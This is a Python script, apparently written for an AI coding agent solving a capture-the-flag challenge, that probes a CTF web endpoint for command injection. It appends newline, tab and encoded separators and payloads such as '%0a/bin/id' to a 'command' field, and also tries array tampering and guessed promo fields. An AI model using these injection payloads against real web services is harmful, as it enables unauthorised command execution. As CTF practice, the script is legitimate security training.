#!/usr/bin/env python3
from __future__ import annotations

import html
import re
import urllib.parse
from pathlib import Path
from urllib.error import HTTPError
from urllib.request import Request, urlopen


URL = "http://challenges.ringzer0ctf.com:10346/make.php"
OUT = Path(__file__).resolve().parent / "probe_variants_output"


def request(method: str, path_query: str = "", body: bytes | None = None, ctype: str = "application/x-www-form-urlencoded") -> tuple[int, str]:
    url = URL + path_query
    headers = {"User-Agent": "codex-ctf-variant/1.0"}
    if body is not None:
        headers["Content-Type"] = ctype
    req = Request(url, data=body, headers=headers, method=method)
    try:
        with urlopen(req, timeout=15) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def extract(body: str) -> str:
    m = re.search(r"<pre>(.*?)</pre>", body, flags=re.S | re.I)
    if not m:
        return "(no pre)"
    return html.unescape(re.sub(r"<.*?>", "", m.group(1))).strip() or "(empty pre)"


def main() -> int:
    OUT.mkdir(exist_ok=True)
    default = "/h0h0h0/mkgf"
    cases: list[tuple[str, str, bytes | None, str]] = []
    for suffix in [
        "\tX",
        "\nX",
        "\rX",
        "\vX",
        "\fX",
        "%0aX",
        "/",
        "//",
        "/0",
        "/000",
        "/gift",
        "/FLAG",
        "#X",
        "%23X",
        "%0a/bin/id",
        "%0a/usr/bin/id",
        "%0a/h0h0h0/mkgf",
    ]:
        # Literal percent cases go into raw body so `%0a` reaches server decoding once.
        if "%" in suffix:
            raw = ("command=" + urllib.parse.quote(default, safe="/") + suffix).encode()
        else:
            raw = urllib.parse.urlencode({"command": default + suffix}).encode()
        cases.append(("POST", "", raw, "application/x-www-form-urlencoded"))
    cases.extend(
        [
            ("GET", "?command=" + urllib.parse.quote(default, safe="/"), None, "application/x-www-form-urlencoded"),
            ("POST", "", b"command[]=/h0h0h0/mkgf&command[]=x", "application/x-www-form-urlencoded"),
            ("POST", "", b"command=/h0h0h0/mkgf&promo=santaandelvesbelieveinyou", "application/x-www-form-urlencoded"),
            ("POST", "", b"command=/h0h0h0/mkgf&code=santaandelvesbelieveinyou", "application/x-www-form-urlencoded"),
            ("POST", "", b"command=/h0h0h0/mkgf&pattern=santaandelvesbelieveinyou", "application/x-www-form-urlencoded"),
            ("POST", "", b"command=/h0h0h0/mkgf&promotion=santaandelvesbelieveinyou", "application/x-www-form-urlencoded"),
        ]
    )
    seen = {}
    for i, (method, query, body, ctype) in enumerate(cases):
        status, text = request(method, query, body, ctype)
        out = extract(text)
        (OUT / f"{i:02d}.html").write_text(text, encoding="utf-8")
        label = body.decode("utf-8", "replace") if body else query
        print(f"=== {i:02d} {method} {label!r} ===")
        print(f"status={status} len={len(text)}")
        print(out)
        print()
        seen.setdefault(out, 0)
        seen[out] += 1
    print("=== distinct pre outputs ===")
    for out, count in seen.items():
        print(f"[{count}] {out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
